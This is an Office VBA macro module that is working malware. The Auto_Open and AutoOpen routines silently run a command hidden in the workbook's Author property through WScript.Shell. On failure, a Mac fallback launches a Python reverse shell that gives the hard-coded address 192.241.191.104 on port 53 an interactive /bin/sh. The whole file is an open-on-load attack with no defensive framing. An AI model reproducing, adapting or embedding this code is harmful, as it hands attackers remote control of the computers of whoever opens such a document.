Attribute VB_Name = "Module1"
Sub Auto_Open()
Call winshell
End Sub
 
Sub AutoOpen()
Call winshell
End Sub
 
Function winshell() As Object
    On Error GoTo ErrorHandler
    Err.Clear
    
    ' get / execute powershell command from doc property
    Dim ps As String
    ps = ActiveWorkbook.BuiltinDocumentProperties("Author").Value
    Dim Obj As Object
    Set Obj = CreateObject("WScript.Shell")
    Obj.Run ps, 0
 
' winshell failed, try macshell
ErrorHandler:
    macshell
 
Application.DisplayAlerts = False
End Function
 
Function macshell()
    On Error Resume Next
    Err.Clear
    
    scriptToRun = "do shell script ""python -c 'import urllib2,socket,subprocess,os; s=socket.socket(socket.AF_INET,socket.SOCK_STREAM); s.connect((\""192.241.191.104\"",53)); os.dup2(s.fileno(),0); os.dup2(s.fileno(),1); os.dup2(s.fileno(),2);p=subprocess.call([\""/bin/sh\"",\""-i\""]);' &"""
    res = MacScript(scriptToRun)
End Function



